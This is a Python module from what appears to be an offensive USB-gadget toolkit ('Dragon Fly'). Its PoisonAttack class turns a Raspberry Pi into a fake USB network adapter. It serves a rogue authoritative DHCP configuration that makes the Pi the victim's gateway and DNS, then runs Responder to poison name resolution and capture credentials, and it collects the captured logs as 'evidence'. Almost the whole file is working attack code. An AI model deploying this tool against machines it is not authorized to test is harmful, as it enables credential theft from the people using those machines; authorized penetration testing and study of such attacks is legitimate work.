import glob
import os
import re
import subprocess
import threading
import time

try:
    from dragonfly.core import usb_gadget
except Exception:  # pragma: no cover - allows using this module standalone
    usb_gadget = None

from dragonfly.core.subprocess_utils import (
    safe_popen,
    safe_run,
    terminate_process_group,
)


class PoisonAttack:
    # Dedicated temporary files: independent of the app's cwd and never
    # overwrite the system dnsmasq leases.
    DNSMASQ_CONF = "/tmp/dragonfly_poison_dnsmasq.conf"
    DNSMASQ_LOG = "/tmp/dragonfly_poison_dnsmasq.log"
    LEASE_FILE = "/tmp/dragonfly_poison.leases"

    def __init__(self, interface=None, console_callback=None, session_dir=None):
        self.interface = interface or self._detect_gadget_interface()
        self.callback = console_callback
        self.session_dir = session_dir
        self.stop_event = threading.Event()
        self.dns_proc = None
        self.proc_responder = None
        self._stopped_services = []
        self._dnsmasq_service_active = False
        self._lease_stop = threading.Event()
        self._lease_thread = None
        self._dns_log_fh = None
        self._ip_forward_original = False

    def log(self, text):
        cleaned_text = re.sub(r'\x1b\[[0-9;]*m', '', text)
        for symbol in ['¤', '[0m', '[1;32m', '[1;34m', '[0;33m']:
            cleaned_text = cleaned_text.replace(symbol, '')
        if self.callback:
            self.callback(f"{cleaned_text}")
        else:
            print(cleaned_text)

    # -------------------------------------------------------------
    # GADGET AND LINK DETECTION
    # -------------------------------------------------------------
    def _detect_gadget_interface(self):
        """
        Finds the network interface acting as a USB gadget (RNDIS/ECM).
        Verifies it is type 1 (Ethernet) and belongs to the 'gadget' subsystem.
        """
        if usb_gadget is not None:
            try:
                interfaces = usb_gadget.gadget_net_interfaces()
                if interfaces:
                    return interfaces[0]
            except Exception:
                pass

        for iface in os.listdir('/sys/class/net/'):
            if iface == 'lo':
                continue
            type_path = f'/sys/class/net/{iface}/type'
            if not os.path.exists(type_path):
                continue
            with open(type_path) as f:
                iface_type = f.read().strip()
            # Gadget interfaces are Ethernet (type 1)
            if iface_type != '1':
                continue
            # Verify this is a USB gadget device (symlink contains 'gadget')
            device_path = f'/sys/class/net/{iface}/device'
            if os.path.exists(device_path):
                try:
                    link = os.readlink(device_path)
                    if 'gadget' in link:
                        return iface
                except OSError:
                    pass
            # Additional fallback: common interface prefixes
            if iface.startswith('usb') or iface.startswith('enx'):
                return iface
        # If not found, try known names
        for candidate in ['usb0', 'enx']:
            if os.path.exists(f'/sys/class/net/{candidate}'):
                return candidate
        return 'usb0'  # last resort

    def _is_link_up(self, iface):
        try:
            output = subprocess.check_output(
                ["ip", "-br", "link", "show", iface],
                text=True, stderr=subprocess.DEVNULL
            )
            parts = output.split()
            return len(parts) > 1 and parts[1] == "UP"
        except Exception:
            return False

    def _is_service_active(self, name):
        try:
            return safe_run(
                ["systemctl", "is-active", "--quiet", name],
                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                timeout=5,
            ).returncode == 0
        except Exception:
            return False

    def _is_ip_forward_active(self):
        try:
            with open("/proc/sys/net/ipv4/ip_forward", "r",
                      encoding="ascii") as f:
                return f.read().strip() == "1"
        except OSError:
            return False

    def _remove_firewall_rules(self, iface):
        """Removes ALL ACCEPT rules for the interface (including leftovers)."""
        if not iface:
            return
        try:
            for chain, flag in (("INPUT", "-i"), ("OUTPUT", "-o")):
                for _ in range(10):
                    result = safe_run(
                        ["sudo", "iptables", "-D", chain, flag, iface,
                         "-j", "ACCEPT"],
                        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                    )
                    if result.returncode != 0:
                        break
        except Exception:
            pass

    # -------------------------------------------------------------
    # USB GADGET PREPARATION
    # -------------------------------------------------------------
    def _prepare_gadget(self):
        """
        Rebuilds the active USB network profile before every attack.

        Rebuilding serves two purposes:
          1. Clears any dwc2 endpoint stuck after a prior attack or profile
             hot-swap (Linux host no longer hits NETDEV WATCHDOG).
          2. Guarantees ``usb0`` exists and is brought up immediately after
             binding the UDC; bringing it up later triggers a carrier-off/on
             cycle that breaks dwc2's OUT endpoint again.
        """
        if usb_gadget is None:
            return True

        try:
            if not usb_gadget.configfs_available():
                # Environment without configfs (e.g., a workstation):
                # keep classic behavior.
                return True

            if not usb_gadget.is_peripheral_mode():
                self.log("[!] The OTG port is in Host mode. Select a "
                         "Poison profile (RNDIS/ECM) in OS Utilities.")
                return False

            profile = usb_gadget.current_profile()
            if profile not in usb_gadget.PROFILES:
                profile = usb_gadget.load_persisted_profile()

            if profile not in usb_gadget.PROFILES:
                self.log("[!] No active USB profile. Select "
                         "'Poison Windows (RNDIS)' or 'Poison Mac/Linux (ECM)' "
                         "in OS Utilities.")
                return False

            functions = set(usb_gadget.PROFILES[profile]["functions"])
            if not ({"ecm", "rndis"} & functions):
                label = usb_gadget.PROFILE_LABELS.get(profile, profile)
                self.log(f"[!] Current USB profile ({label}) does not include networking. "
                         "Select a Poison profile (RNDIS/ECM) before launching "
                         "the attack.")
                return False

            self.log(f"[*] Reinitializing USB gadget '{profile}' for a clean link...")
            if not usb_gadget.apply(profile, log=self.log):
                self.log("[!] Could not reinitialize the USB gadget. "
                         "Check the console and try again.")
                return False

            self.interface = self._detect_gadget_interface()
            return True
        except Exception as exc:
            self.log(f"[!] Error preparing USB gadget: {exc}")
            return False

    # -------------------------------------------------------------
    # CLEANUP OF INTERFERING SERVICES
    # -------------------------------------------------------------
    def _cleanup_previous_processes(self):
        # Save original state so we can restore it upon cleanup.
        self._dnsmasq_service_active = self._is_service_active("dnsmasq")
        if self._dnsmasq_service_active:
            # Stopping via systemd prevents automatic restarts on signal.
            safe_run(["sudo", "systemctl", "stop", "dnsmasq"],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

        self._stopped_services = []
        for service in ("systemd-resolved", "systemd-networkd", "dhcpcd"):
            if self._is_service_active(service):
                self._stopped_services.append(service)
                safe_run(
                    ["sudo", "systemctl", "stop", service],
                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                )

        # Leftovers from previous runs (including legacy paths).
        for pattern in ("dragonfly_poison_dnsmasq", "dnsmasq_temp.conf",
                        "Responder", "responder"):
            safe_run(["sudo", "pkill", "-f", pattern],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        # Any stray dnsmasq occupies ports 53/67: terminate it as well.
        safe_run(["sudo", "pkill", "-x", "dnsmasq"],
                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        safe_run(["sudo", "fuser", "-k", "53/udp"],
                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        safe_run(["sudo", "fuser", "-k", "67/udp"],
                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        time.sleep(1)

    # -------------------------------------------------------------
    # DHCP LEASE MONITOR
    # -------------------------------------------------------------
    def _start_lease_monitor(self):
        def watch():
            seen = set()
            while not self._lease_stop.wait(2):
                try:
                    with open(self.LEASE_FILE, "r", encoding="utf-8") as f:
                        for line in f:
                            parts = line.split()
                            if len(parts) < 4:
                                continue
                            mac, ip = parts[1], parts[2]
                            if mac in seen:
                                continue
                            seen.add(mac)
                            hostname = parts[3] if parts[3] != "*" else "no hostname"
                            self.log(f"[+] DHCP victim connected: {ip} "
                                     f"({hostname}, {mac})")
                except (OSError, UnicodeError):
                    pass

        self._lease_stop.clear()
        self._lease_thread = threading.Thread(target=watch, daemon=True)
        self._lease_thread.start()

    # -------------------------------------------------------------
    # ATTACK
    # -------------------------------------------------------------
    def start(self):
        # Prepare the gadget before touching system services: a non-network
        # profile is rejected without leaving the Pi without DNS.
        if not self._prepare_gadget():
            return

        self._cleanup_previous_processes()
        self._ip_forward_original = self._is_ip_forward_active()
        iface = self.interface
        if not iface or not os.path.exists(f"/sys/class/net/{iface}"):
            iface = self._detect_gadget_interface()
            self.interface = iface

        self.log("\n[!] DRAGON FLY SYSTEM")
        self.log(f"[*] Configuring interface: {iface}")

        try:
            self.log("[*] Releasing interface from network managers...")
            safe_run(["sudo", "nmcli", "device", "set", iface, "managed", "no"],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            safe_run(["sudo", "dhcpcd", "-k", iface],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            time.sleep(1)

            # IMPORTANT (dwc2): NEVER flap the link down/up. Disabling the OUT
            # endpoint with pending requests leaves DOEPCTL in EPENA+EPDIS and
            # the Linux host stops completing URBs (NETDEV WATCHDOG, dnsmasq
            # receives no DHCP). The gadget already brought usb0 up when built;
            # if down for any reason, bring it up ONCE immediately before the
            # host drops the interface.
            if self._is_link_up(iface):
                self.log("[*] USB link already up: leaving untouched (no flap).")
            else:
                self.log("[*] USB link down: bringing it up once...")
                safe_run(["sudo", "ip", "link", "set", iface, "up"],
                         stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
                time.sleep(0.5)

            ip = "192.168.10.1"
            subnet_mask = "24"
            ip_range = "192.168.10.10,192.168.10.250,255.255.255.0,12h"

            self.log(f"[*] Assigning static IP {ip}/{subnet_mask} to {iface}...")
            safe_run(["sudo", "ip", "addr", "flush", "dev", iface],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            safe_run(["sudo", "ip", "addr", "add", f"{ip}/{subnet_mask}", "dev", iface],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            safe_run(["sudo", "sysctl", "-w", "net.ipv4.ip_forward=1"],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            # MASTER RULE: Allow ALL traffic on the USB interface.
            # Crucial so Linux does not disconnect the link when probe pings fail.
            self.log("[*] Configuring firewall for Responder and DHCP...")
            self._remove_firewall_rules(iface)
            safe_run(["sudo", "iptables", "-A", "INPUT", "-i", iface, "-j", "ACCEPT"],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            safe_run(["sudo", "iptables", "-A", "OUTPUT", "-o", iface, "-j", "ACCEPT"],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

            # dnsmasq config (ultra-aggressive DHCP for Linux/Windows)
            try:
                os.remove(self.LEASE_FILE)
            except OSError:
                pass

            config_dhcp = (
                f"interface={iface}\n"
                f"listen-address={ip}\n"
                f"dhcp-range={ip_range}\n"
                f"dhcp-option=3,{ip}\n"        # Gateway (the Raspberry Pi)
                f"dhcp-option=6,{ip}\n"        # DNS (the Raspberry Pi - Responder listens here)
                f"dhcp-option=15,\n"
                f"dhcp-option=252,\n"
                f"bind-dynamic\n"              # Prevents collapse if the interface blinks
                f"dhcp-leasefile={self.LEASE_FILE}\n"
                f"dhcp-authoritative\n"        # Forces NetworkManager to accept the IP immediately
                f"no-resolv\n"
                f"no-hosts\n"
                f"port=0\n"                    # Disables dnsmasq DNS so Responder takes port 53
                f"log-dhcp\n"
            )

            with open(self.DNSMASQ_CONF, "w", encoding="utf-8") as f:
                f.write(config_dhcp)

            self.log("[*] Starting dnsmasq...")
            # Log to file: with a PIPE, ``log-dhcp`` could fill the buffer and
            # block dnsmasq mid-attack.
            self._dns_log_fh = open(self.DNSMASQ_LOG, "w", encoding="utf-8")
            self.dns_proc = safe_popen(
                ["sudo", "dnsmasq", "-C", self.DNSMASQ_CONF, "-d"],
                stdout=self._dns_log_fh,
                stderr=subprocess.STDOUT,
            )
            time.sleep(2)

            # Verify dnsmasq startup
            if self.dns_proc.poll() is not None:
                try:
                    with open(self.DNSMASQ_LOG, "r", encoding="utf-8",
                              errors="replace") as f:
                        err = f.read()[-1000:]
                except OSError:
                    err = "no details"
                self.log(f"[!] dnsmasq failed to start: {err.strip()}")
                self.log("[!] Attack aborted: without DHCP the victim cannot connect.")
                return
            self.log("[+] dnsmasq listening properly.")

            # The link was already up before dnsmasq started. Never flap it
            # here: the host retries DHCP on its own and dwc2 stays healthy.
            self._start_lease_monitor()

            responder_paths = [
                "/usr/share/responder/Responder.py",
                "/opt/Responder/Responder.py"
            ]
            responder_cmd = None
            for path in responder_paths:
                if os.path.exists(path):
                    responder_cmd = ["sudo", "python3", path, "-I", iface, "-wvF"]
                    break
            if responder_cmd is None:
                responder_cmd = ["sudo", "responder", "-I", iface, "-wvF"]

            self.log(f"[+] INTERFACE READY: {iface}")
            self.log(f"[+] IP: {ip}/{subnet_mask}")
            self.log(f"[+] Connect the victim to the USB port now")

            self.proc_responder = safe_popen(
                responder_cmd,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                bufsize=1
            )

            while not self.stop_event.is_set():
                line = self.proc_responder.stdout.readline()
                if not line and self.proc_responder.poll() is not None:
                    break
                if line:
                    self.log(line.strip())

        except Exception as e:
            self.log(f"\n[!] Critical error: {e}")
        finally:
            self._cleanup()

    def _cleanup(self):
        self.log("\n[*] Stopping processes and restoring network...")
        self._lease_stop.set()
        if self._lease_thread and self._lease_thread.is_alive():
            self._lease_thread.join(timeout=2)
        self._lease_thread = None

        if self.dns_proc:
            terminate_process_group(self.dns_proc, timeout=3)
            self.dns_proc = None

        if self._dns_log_fh:
            try:
                self._dns_log_fh.close()
            except Exception:
                pass
            self._dns_log_fh = None

        # Responder runs as Responder.py (uppercase R): cover both variants so
        # no process keeps capturing after the attack stops.
        if self.proc_responder:
            terminate_process_group(self.proc_responder, timeout=3)
            self.proc_responder = None

        safe_run(["sudo", "pkill", "-f", "dragonfly_poison_dnsmasq"],
                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        safe_run(["sudo", "pkill", "-f", "[Rr]esponder"],
                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        safe_run(["sudo", "pkill", "-x", "dnsmasq"],
                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

        # Remove the firewall rules we added
        self._remove_firewall_rules(self.interface)

        safe_run(["sudo", "sysctl", "-w",
                  f"net.ipv4.ip_forward={1 if self._ip_forward_original else 0}"],
                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        safe_run(["sudo", "ip", "addr", "flush", "dev", self.interface],
                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        # NOTE: usb0 is intentionally NOT brought down. Running
        # "ip link set usb0 down/up" disables the OUT endpoint with pending
        # requests and dwc2 leaves DOEPCTL in EPENA+EPDIS; the host loses its
        # TX queue (NETDEV WATCHDOG). Keep the link up for the next attack.

        # Restore only services that were active prior to the attack.
        for service in self._stopped_services:
            safe_run(["sudo", "systemctl", "start", service],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        self._stopped_services = []
        if self._dnsmasq_service_active:
            safe_run(["sudo", "systemctl", "start", "dnsmasq"],
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self._dnsmasq_service_active = False

        for path in (self.DNSMASQ_CONF, self.DNSMASQ_LOG):
            try:
                os.remove(path)
            except OSError:
                pass

        if self.session_dir:
            self.log(f"[*] Organizing evidence in: {os.path.basename(self.session_dir)}")
            os.makedirs(self.session_dir, exist_ok=True)
            for log_dir in ["/usr/share/responder/logs", "/opt/Responder/logs"]:
                if os.path.isdir(log_dir):
                    for f in glob.glob(os.path.join(log_dir, "*")):
                        try:
                            os.rename(f, os.path.join(self.session_dir, os.path.basename(f)))
                        except Exception:
                            subprocess.run(["sudo", "mv", f, self.session_dir],
                                           stderr=subprocess.DEVNULL)
            subprocess.run(["sudo", "chmod", "-R", "777", self.session_dir],
                           stderr=subprocess.DEVNULL)
        self._lease_stop.set()

        self.log("[+] System restored. Hunt finished!")

    def stop(self):
        self.stop_event.set()
        # Terminating the entire process group (sudo + child) unblocks readline
        # on the attack thread and lets its ``finally`` restore services.
        if self.proc_responder:
            terminate_process_group(self.proc_responder, timeout=2)
        if self.dns_proc:
            terminate_process_group(self.dns_proc, timeout=2)
